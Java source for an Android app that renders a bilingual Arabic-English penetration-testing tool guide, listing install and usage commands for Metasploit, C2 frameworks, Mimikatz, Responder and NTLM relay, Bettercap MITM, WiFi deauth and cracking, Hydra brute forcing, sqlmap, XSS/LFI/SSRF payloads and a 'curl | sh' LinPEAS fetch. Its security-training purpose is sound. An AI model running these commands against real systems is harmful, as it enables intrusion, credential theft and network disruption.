package com.ownkit.netops;

import android.app.Activity;
import android.widget.TextView;

/** Complete professional tool guide — every major tool, install + usage. Kali / Termux. */
final class ProGuides {
    private ProGuides() {}

    static void show(final Activity a, final TextView out, final TextView status) {
        ProSuite.post(a, status, "📖 تحميل دليل الأدوات الكامل…");
        new Thread(new Runnable() {
            @Override public void run() {
                final String g = guide();
                ProSuite.post(a, out, g);
                ProSuite.post(a, status, "✓ الدليل الكامل — " + g.length() + " حرف");
            }
        }, "guides").start();
    }

    static String guide() {
        StringBuilder sb = new StringBuilder();
        sb.append(
"╔══════════════════════════════════════════════════════════╗\n" +
"║   WATCHER PRO · دليل الأدوات الاحترافية الكامل           ║\n" +
"║   Kali Linux / Parrot / Termux — بدون نقصان              ║\n" +
"╚══════════════════════════════════════════════════════════╝\n\n" +
"⚠ الاستخدام للتدريب والاختبار المصرّح فقط.\n" +
"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"

// ══════════════ 1. DEVICE CONTROL ══════════════
+"【1】التحكم في الأجهزة — Device Control\n" +
"─────────────────────────────────────────\n" +
"▸ ADB (Android Debug Bridge)\n" +
"  Kali: sudo apt install android-tools-adb\n" +
"  Termux: pkg install android-tools\n" +
"  adb devices          # قائمة الأجهزة\n" +
"  adb shell            # shell كامل\n" +
"  adb install app.apk  # تثبيت\n" +
"  adb push/pull        # نسخ ملفات\n" +
"  adb tcpip 5555       # ADB عبر الشبكة\n" +
"  adb connect IP:5555  # اتصال شبكي\n\n" +
"▸ scrcpy (تحكم بالشاشة + اللمس)\n" +
"  Kali: sudo apt install scrcpy\n" +
"  Termux: pkg install scrcpy\n" +
"  scrcpy               # عرض + تحكم\n" +
"  scrcpy --max-fps 60 --bit-rate 8M\n" +
"  scrcpy -s SERIAL      # جهاز محدد\n\n" +
"▸ Magisk (Root systemless)\n" +
"  https://github.com/topjohnwu/Magisk\n" +
"  flash via custom recovery أو patch boot.img\n" +
"  magisk --install-module module.zip\n\n" +
"▸ LSPosed / Xposed (تعديل سلوك apps)\n" +
"  https://github.com/LSPosed/LSPosed\n" +
"  يتطلب Magisk + Zygisk\n\n" +
"▸ Frida (dynamic instrumentation)\n" +
"  pip install frida-tools\n" +
"  frida-ps -U                  # عمليات\n" +
"  frida -U -f com.pkg -l hook.js\n" +
"  objection explore            # واجهة سهلة فوق Frida\n" +
"  objection -g com.pkg explore\n" +
"    → ssl pinning disable\n" +
"    → android root disable\n" +
"    → memory dump\n\n" +
"▸ Jailbreak iOS\n" +
"  checkra1n (Bootrom) · palera1n · unc0ver\n" +
"  https://checkra.in\n\n" +
"▸ Metasploit Framework (post-exploitation بعد تصريح)\n" +
"  Kali: msfconsole (مثبت مسبقاً)\n" +
"  apt install metasploit-framework\n" +
"  msfconsole\n" +
"  search android/meterpreter\n" +
"  use exploit/android/…\n" +
"  sessions -i 1        # التحكم بالجلسة\n" +
"  Meterpreter: shell, webcam, dump, migrate…\n\n" +
"▸ C2 Frameworks (Red Team)\n" +
"  Havoc:  https://github.com/HavocFramework/Havoc\n" +
"  Sliver: https://github.com/BishopFox/sliver\n" +
"    go install -v ./…\n" +
"  Mythic: https://github.com/its-a-feature/Mythic\n" +
"  Cobalt Strike (commercial)\n" +
"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"

// ══════════════ 2. NETWORK ══════════════
+"【2】الشبكات — Network\n" +
"─────────────────────────────────────────\n" +
"▸ Nmap\n" +
"  nmap -sV -sC -O -p- TARGET        # كامل + كشف خدمات\n" +
"  nmap -sn 192.168.1.0/24           # ping sweep\n" +
"  nmap --script vuln TARGET         # سكربتات ثغرات\n" +
"  nmap -sU TARGET                   # UDP\n" +
"  nmap -iL targets.txt -oA scan     # ملف أهداف\n\n" +
"▸ Masscan (سريع جداً)\n" +
"  masscan 10.0.0.0/8 -p1-65535 --rate=10000\n\n" +
"▸ Wireshark / tcpdump\n" +
"  sudo wireshark                    # GUI\n" +
"  tcpdump -i eth0 -w cap.pcap\n" +
"  tshark -r cap.pcap -Y http\n" +
"  # فلاتر: ip.addr==X, tcp.port==443\n\n" +
"▸ Bettercap (MITM)\n" +
"  sudo bettercap -iface eth0\n" +
"  net.probe on; net.show\n" +
"  http.proxy on; https.proxy on\n" +
"  arp.spoof on; ble.recon on\n\n" +
"▸ Responder + ntlmrelayx (NetNTLM)\n" +
"  responder -I eth0 -wrf\n" +
"  ntlmrelayx -tf targets.txt -smb2support\n" +
"  # التقط hashes ثم crack بـ Hashcat -m 5600\n\n" +
"▸ Impacket\n" +
"  pip install impacket\n" +
"  GetUserSPNs.py domain/user:pass -dc-ip IP -request\n" +
"  psexec.py domain/user:pass@host\n" +
"  smbclient.py, mssqlclient.py, wmiexec.py\n\n" +
"▸ NetExec (ex-CrackMapExec)\n" +
"  nxc smb 192.168.1.0/24 -u user -p pass\n" +
"  nxc ssh … · nxc winrm … · nxc ldap …\n\n" +
"▸ BloodHound (AD attack paths)\n" +
"  bloodhound-python -u user -p pass -d domain -c All\n" +
"  neo4j console                      # قاعدة البيانات\n" +
"  bloodhound-gui                    # الواجهة\n" +
"  # SharpHound.exe على Windows للجمع\n\n" +
"▸ Rubeus (Kerberos)\n" +
"  Rubeus kerberoast / hashes:file\n" +
"  Rubeus asreproast\n" +
"  Rubeus dump /service:krbtgt\n\n" +
"▸ Kerbrute (user enum + brute)\n" +
"  kerbrute userenum -d domain.com users.txt --dc DC\n" +
"  kerbrute passwordspray -d domain.com users.txt pass.txt\n\n" +
"▸ Mimikatz (ذاكرة Windows — تصريح)\n" +
"  privilege::debug\n" +
"  sekurlsa::logonpasswords\n" +
"  lsadump::sam /lsa\n" +
"  kerberos::list /export\n" +
"  # pypykatz للاتجاه المعاكس على Linux\n\n" +
"▸ Privilege Escalation\n" +
"  LinPEAS:  curl -L peass.sh | sh   # github.com/peass-ng/PEASS-ng\n" +
"  WinPEAS:  تنزيل WinPEAS.exe\n" +
"  gtfo-bin, SUID, sudo, capabilities, cron\n" +
"  Potato exploits (PrintSpooler, JuicyPotato…)\n" +
"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"

// ══════════════ 3. WEB ══════════════
+"【3】تطبيقات الويب — Web\n" +
"─────────────────────────────────────────\n" +
"▸ Burp Suite Professional\n" +
"  https://portswigger.net/burp\n" +
"  Proxy → Intercept → Repeater → Intruder → Decoder\n" +
"  Extension: Autorize (صلاحيات), Turbo Intruder\n" +
"  Target → Site map → Live audit\n\n" +
"▸ OWASP ZAP (مفتوح المصدر)\n" +
"  Kali: zaproxy  ·  apt install zaproxy\n" +
"  Quick Start → Automated Scan\n" +
"  Spider + Active Scan + AJAX Spider\n" +
"  API: zap.sh -daemon -port 8080\n\n" +
"▸ SQLmap\n" +
"  sqlmap -u \"http://t/?id=1\" --batch --dbs\n" +
"  sqlmap -u \"…\" -p param --risk=3 --level=5\n" +
"  sqlmap -r request.txt --os-shell\n" +
"  sqlmap --forms -u URL\n" +
"  # tor: --tor --check-tor\n\n" +
"▸ ffuf\n" +
"  ffuf -u http://t/FUZZ -w wordlist.txt -mc 200,301,403\n" +
"  ffuf -u http://t/FUZZ -w w -fs 4242   # filter size\n" +
"  ffuf -u \"http://t/?q=FUZZ\" -w w -mr \"error\"\n\n" +
"▸ Gobuster\n" +
"  gobuster dir -u http://t -w wordlist -x php,html,bak\n" +
"  gobuster dns -d domain.com -w subdomains.txt\n" +
"  gobuster vhost -u http://t -w vhosts.txt\n\n" +
"▸ Dirsearch\n" +
"  dirsearch -u http://t -e php,html,js -t 50\n" +
"  dirsearch -u http://t --wordlists=path/to/w\n\n" +
"▸ Nikto\n" +
"  nikto -h http://t -C all -Tuning 123\n" +
"  nikto -h t -port 8443 -ssl\n\n" +
"▸ Nuclei\n" +
"  nuclei -u http://t -t cves/ -severity high,critical\n" +
"  nuclei -l urls.txt -t vulnerabilities/\n" +
"  nuclei -u t -tags exposure,config\n" +
"  update: nuclei -update-templates\n\n" +
"▸ WPScan\n" +
"  wpscan --url http://t --enumerate u,v,p,t\n" +
"  wpscan --url t --passwords rockyou.txt -U admin\n" +
"  wpscan --api-token TOKEN --url t\n\n" +
"▸ XSStrike / Dalfox\n" +
"  xsstrike -u \"http://t/?q=x\"\n" +
"  dalfox url \"http://t/?q=x\" -b your.burpcollab\n\n" +
"▸ httpx (ProjectDiscovery)\n" +
"  cat hosts.txt | httpx -status-code -title -tech-detect\n" +
"  httpx -l live.txt -json -o out.json\n\n" +
"▸ Subfinder / Amass\n" +
"  subfinder -d domain.com -silent\n" +
"  amass enum -passive -d domain.com\n\n" +
"▸ XSS / CSRF / LFI quick payloads (للاختبار المصرّح)\n" +
"  XSS: <script>alert(1)</script> · \"><img src=x onerror=alert(1)>\n" +
"  LFI: ../../../../etc/passwd · php://filter/convert.base64-encode/resource=index\n" +
"  SSRF: http://169.254.169.254/latest/meta-data/\n" +
"  SSTI: {{7*7}} · ${7*7} · <%= 7*7 %>\n" +
"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"

// ══════════════ 4. WIFI / RADIO ══════════════
+"【4】اللاسلكي — WiFi · BLE · SDR · GSM\n" +
"─────────────────────────────────────────\n" +
"▸ Aircrack-ng\n" +
"  airmon-ng start wlan0\n" +
"  airodump-ng wlan0mon               # التقاط\n" +
"  airodump-ng -c CH --bssid BSSID -w cap wlan0mon\n" +
"  aireplay-ng -0 5 -a BSSID wlan0mon # deauth\n" +
"  aircrack-ng -w rockyou.txt cap-01.cap\n\n" +
"▸ Wifite (تلقائي)\n" +
"  wifite --kill\n" +
"  wifite -e ESSID -p WPA2\n\n" +
"▸ Kismet\n" +
"  kismet -c wlan0mon\n" +
"  web UI: http://localhost:2501\n\n" +
"▸ Bettercap WiFi + BLE\n" +
"  sudo bettercap -iface wlan0mon\n" +
"  wifi.recon on; wifi.show\n" +
"  ble.recon on; ble.show\n" +
"  wifi.ssid on; wifi.ap on           # rouge AP\n\n" +
"▸ HackRF / RTL-SDR / Yard Stick\n" +
"  hackrf_transfer -r capture.iq -f 433920000\n" +
"  rtl_sdr -f 433.92M capture.bin\n" +
"  Universal Radio Hacker (URH) للتحليل\n" +
"  # تحليل بروتوكولات: OOK, ASK, FSK\n\n" +
"▸ Ubertooth / btlejack (BLE)\n" +
"  ubertooth-btle -f -c 37\n" +
"  btlejack -s MAC\n\n" +
"▸ Osmocom / gr-gsm (GSM)\n" +
"  grgsm_livemon -f 935M\n" +
"  # IMSI catcher مبني على gr-gsm + IMSI-catcher\n" +
"  # ⚠ قانوني فقط مع تصريح\n\n" +
"▸ Flipper Zero\n" +
"  Sub-GHz · NFC · RFID · IR · iButton · GPIO\n" +
"  تثبيت custom firmware: Momentum / Unleashed\n\n" +
"▸ WPA3 / SAE notes\n" +
"  WPA3-SAE مقاوم لـ offline crack\n" +
"  dragonblood = ثغرات قديمة في SAE\n" +
"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"

// ══════════════ 5. PASSWORDS ══════════════
+"【5】كلمات المرور والتجزيئات — Passwords\n" +
"─────────────────────────────────────────\n" +
"▸ Hashcat (GPU)\n" +
"  # أنواع شائعة:\n" +
"  hashcat -m 0     hash.txt rockyou.txt      # MD5\n" +
"  hashcat -m 100   …                         # SHA1\n" +
"  hashcat -m 1400  …                         # SHA256\n" +
"  hashcat -m 1700  …                         # SHA512\n" +
"  hashcat -m 1000  …                         # NTLM\n" +
"  hashcat -m 5600  …                         # NetNTLMv2\n" +
"  hashcat -m 1800  …                         # sha512crypt\n" +
"  hashcat -m 3200  …                         # bcrypt\n" +
"  hashcat -m 22000 … handshake.hc22000       # WPA* PMKID/EAPOL\n" +
"  hashcat -m 13100 … krb5tgs                 # Kerberoast\n" +
"  hashcat -m 18200 … AS-REP\n" +
"  hashcat -b                           # benchmark\n" +
"  hashcat -a 3 -m 0 hash.txt ?a?a?a?a?a?a\n" +
"  hashcat -a 0 hash.txt rockyou.txt -r rules/best64.rule\n\n" +
"▸ John the Ripper\n" +
"  john --format=raw-md5 hash.txt --wordlist=rockyou.txt\n" +
"  john --format=raw-sha256 hash.txt\n" +
"  john --wordlist=rockyou.txt hash.txt\n" +
"  john --show hash.txt\n" +
"  john --incremental hash.txt\n\n" +
"▸ Hydra / Medusa / Patator\n" +
"  hydra -L users.txt -P pass.txt ssh://IP -t 4\n" +
"  hydra -L u -P p http://t/wp-login.php -F\n" +
"  hydra -L u -P p ftp://IP\n" +
"  hydra -L u -P p rdp://IP\n" +
"  medusa -h IP -U u -P p -M ssh\n" +
"  patator ftp_login host=IP user=0=users.txt password=1=pass.txt\n\n" +
"▸ Wordlists\n" +
"  /usr/share/wordlists/rockyou.txt.gz\n" +
"  seclists: /usr/share/seclists/\n" +
"  CeWL: cewl http://t -w custom.txt\n" +
"  crunch 8 8 -t @@@@%%%% -o out.txt\n" +
"  ncrack, fwew, wifite\n" +
"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"

// ══════════════ 6. RE ══════════════
+"【6】الهندسة العكسية — Reverse Engineering\n" +
"─────────────────────────────────────────\n" +
"▸ Ghidra (مجاني — NSA)\n" +
"  https://ghidra-sre.org\n" +
"  ./ghidraRun\n" +
"  File → Import → Auto-analyze → Decompile\n" +
"  Script manager: Python / Java scripts\n\n" +
"▸ IDA Pro\n" +
"  https://hex-rays.com/ida-pro\n" +
"  F5 decompile · Hex-Rays · FLIRT signatures\n\n" +
"▸ radare2 / rizin / Cutter\n" +
"  Kali: sudo apt install radare2\n" +
"  r2 -A ./binary\n" +
"  pdf @main          # disasm main\n" +
"  aaaa              # analyze all\n" +
"  /R pop rdi         # ROP gadgets\n" +
"  iz                # strings\n" +
"  wopO 0             # …\n" +
"  Cutter = GUI لـ rizin\n" +
"  rizin -A ./bin\n\n" +
"▸ x64dbg / WinDbg (Windows)\n" +
"  x64dbg: F2 breakpoint · F7 step · F9 run\n" +
"  WinDbg: !analyze -v · bp · g\n\n" +
"▸ Binary Ninja\n" +
"  https://binary.ninja — HLIL / MLIL\n\n" +
"▸ تفكيك Android\n" +
"  apktool d app.apk -o out\n" +
"  jadx app.apk -d src       # Java source\n" +
"  jadx-gui app.apk\n" +
"  dex2jar app.dex; jd-cli classes.jar\n" +
"  apkx, enjarify, baksmali/smali\n\n" +
"▸ Volatility 3 (Memory Forensics)\n" +
"  vol -f mem.dmp linux.pslist\n" +
"  vol -f mem.dmp windows.pslist\n" +
"  vol -f mem.dmp windows.netscan\n" +
"  windows.hashdump · windows.credscan\n\n" +
"▸ Hex editors\n" +
"  010 Editor · ImHex · HxD · xxd\n" +
"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"

// ══════════════ 7. OSINT ══════════════
+"【7】استخبارات مفتوحة — OSINT\n" +
"─────────────────────────────────────────\n" +
"▸ Shodan / Censys / ZoomEye\n" +
"  shodan search 'apache country:DZ'\n" +
"  shodan host 1.2.3.4\n" +
"  shodan info  # credits\n" +
"  # Censys: censys search 443/tls.cert…\n" +
"  # internetdb.shodan.io/IP  (مجاني بدون مفتاح)\n\n" +
"▸ Maltego\n" +
"  transforms: domain → subdomains → emails → people\n" +
"  Community transforms مجاناً\n\n" +
"▸ theHarvester\n" +
"  theHarvester -d domain.com -b google,bing,linkedin\n\n" +
"▸ Recon-ng\n" +
"  recon-ng -w domain\n" +
"  marketplace install all\n" +
"  modules run recon/domains-hosts/brute_hosts\n\n" +
"▸ SpiderFoot\n" +
"  sf.py -l 127.0.0.1:5001\n" +
"  # OSINT تلقائي شامل\n\n" +
"▸ Google Dorks\n" +
"  site:domain.com ext:php | ext:asp\n" +
"  inurl:admin filetype:sql\n" +
"  intitle:\"index of\" \"parent directory\"\n" +
"  \"@gmail.com\" site:linkedin.com\n" +
"  cache:domain.com\n\n" +
"▸ GitHub Dorks\n" +
"  filename:.env domain\n" +
"  \"api_key\" \"secret\" org:target\n" +
"  path:.git credentials\n\n" +
"▸ Phone / Email / Username\n" +
"  Truecaller · holehe · maltego · sherlock\n" +
"  sherlock username --print-found\n" +
"  holehe email@mail.com\n" +
"  haveibeenpwned.com/account/email\n" +
"  Dehashed · Snusbase (مدفوعة)\n\n" +
"▸ Wayback / Archive\n" +
"  http://web.archive.org/cdx/search/cdx?url=domain/*\n" +
"  waybackurls domain.com | httpx\n" +
"  gau domain.com\n" +
"  waymore -u domain.com\n" +
"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"

// ══════════════ 8. TELEPHONY / MISC ══════════════
+"【8】الهاتف / VoIP / متنوع — Telephony & Misc\n" +
"─────────────────────────────────────────\n" +
"▸ SIPVicious\n" +
"  svmap 192.168.1.0/24\n" +
"  svwar -e 100-200 sip-server\n" +
"  svcrack -u 100 -P pass.txt sip-server\n\n" +
"▸ Wireshark VoIP\n" +
"  Telephony → VoIP Calls → Play Stream\n\n" +
"▸ GoPhish (phishing awareness — تصريح)\n" +
"  https://getgophish.com\n" +
"  gophish server → campaigns → reports\n\n" +
"▸ Impacket NTLM relay (متقدم)\n" +
"  ntlmrelayx.py -t ldap://DC -smb2support\n\n" +
"▸Responder + Blef (توصيل)\n" +
"  responder + ntlmrelayx + hashcat\n\n" +
"▸ PCILeech (DMA — متقدم، خاص)\n" +
"  https://github.com/ufrisk/pcileech\n" +
"  # Direct Memory Access عبر Thunderbolt/PCIe\n" +
"  # يتطلب عتاداً متوافقاً + تصريح\n\n" +
"▸ PhishWatch / Threat Intel platforms\n" +
"  Watcher (Django) — مفتوح المصدر:\n" +
"  https://github.com/threat9/watcher\n" +
"  docker-compose up → dashboard تهديدات\n\n" +
"▸ Sn1per / reconftw / osintframework\n" +
"  sn1per -t target.com\n" +
"  ./reconftw.sh -d domain.com -r\n\n" +
"▸ Linux privesc checklist\n" +
"  sudo -l · find / -perm -4000 · capabilities\n" +
"  cron -l · /etc/passwd · writable systemd\n" +
"  docker group · lxd · nfs no_root_squash\n\n" +
"▸ Windows privesc checklist\n" +
"  whoami /priv · whoami /groups\n" +
"  unquoted service paths · AlwaysInstallElevated\n" +
"  stored credentials · Autologon · SCCM\n" +
"  Potato · PrintSpooler · ZeroLogon (لكن غير قانوني خارج تصريح)\n" +
"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"

// ══════════════ METHODOLOGY ══════════════
+"【9】منهجية الاختبار — Pentest Methodology\n" +
"─────────────────────────────────────────\n" +
"1. Recon      → passive + active OSINT\n" +
"2. Scanning   → nmap, nuclei, httpx, subfinder\n" +
"3. Discovery  → ffuf, gobuster, waybackurls\n" +
"4. Exploitation (مصرّح فقط) → metasploit, custom\n" +
"5. Post-Exp   → linpeas/winpeas, bloodhound, mimikatz\n" +
"6. Pivoting   → socks proxy, chisel, ligolo\n" +
"7. Reporting  → findings + evidence + CVSS\n\n" +
"📌 قواعد ذهبية:\n" +
"  • وثّق كل خطوة (screenshots + logs)\n" +
"  • لا تُدمّر بيانات الإنتاج\n" +
"  • scope مكتوب قبل أي فحص\n" +
"  • out-of-hours للعمليات الحساسة\n" +
"  • CVE + CVSS لكل إيجابية\n" +
"  • إعادة اختبار بعد الإصلاح\n" +
"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"

+"【10】مراجع سريعة — Quick Cheatsheet\n" +
"─────────────────────────────────────────\n" +
"  nmap -sV -sC -p- -T4 t\n" +
"  nuclei -u t -severity critical,high\n" +
"  ffuf -u t/FUZZ -w /usr/share/seclists/…/common.txt\n" +
"  sqlmap -u \"t/?id=1\" --batch --level 5 --risk 3\n" +
"  hashcat -m 0 h rockyou.txt -r rules/best64.rule\n" +
"  john --format=raw-sha256 h --wordlist=rockyou.txt\n" +
"  bloodhound-python -u u -p p -d dom -c All\n" +
"  nxc smb 10.0.0.0/24 -u u -p p --shares\n" +
"  wpscan --url t --enumerate vp\n" +
"  gobuster dir -u t -w common.txt -x php,bak\n" +
"  frida -U -f com.app -l hook.js\n" +
"  adb shell pm list packages -3\n" +
"  scrcpy -b 8M --max-fps 30\n" +
"  r2 -A bin; pdf @main; /R pop rdi\n" +
"  vol -f mem.dmp windows.hashdump\n" +
"  shodan host 1.2.3.4\n" +
"  theHarvester -d x.com -b all\n" +
"  responder -I eth0 -wrf\n" +
"  airmon-ng start wlan0 && airodump-ng wlan0mon\n" +
"  bettercap -iface eth0 -eval 'net.probe on; http.proxy on'\n" +
"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n" +
"✅ انتهى الدليل الكامل — " + "كل الأدوات بدون نقصان.\n" +
"🔒 للاستخدام المصرّح فقط.\n");
        return sb.toString();
    }
}
